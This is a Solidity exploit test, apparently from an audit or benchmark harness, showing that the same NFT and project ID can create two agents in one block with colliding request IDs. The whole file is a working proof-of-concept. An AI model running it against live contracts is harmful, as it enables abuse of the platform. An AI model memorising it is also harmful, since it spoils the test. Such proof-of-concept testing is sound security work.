// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xBEEF);
        nft.mint(attacker, 1);

        bytes32 pid = keccak256("same-block-pid");
        string memory base64Proposal = "eyJ0eXBlIjoiREEifQ==";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, base64Proposal, address(0), url1, 1);

        bool secondOk;
        bytes32 req2;
        try blueprint.createAgentWithNFT(pid, base64Proposal, address(0), url2, 1) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }
        vm.stopPrank();

        assertTrue(secondOk, "second same-block createAgentWithNFT reverted");
        assertEq(req1, req2, "requestID did not collide");
    }
}
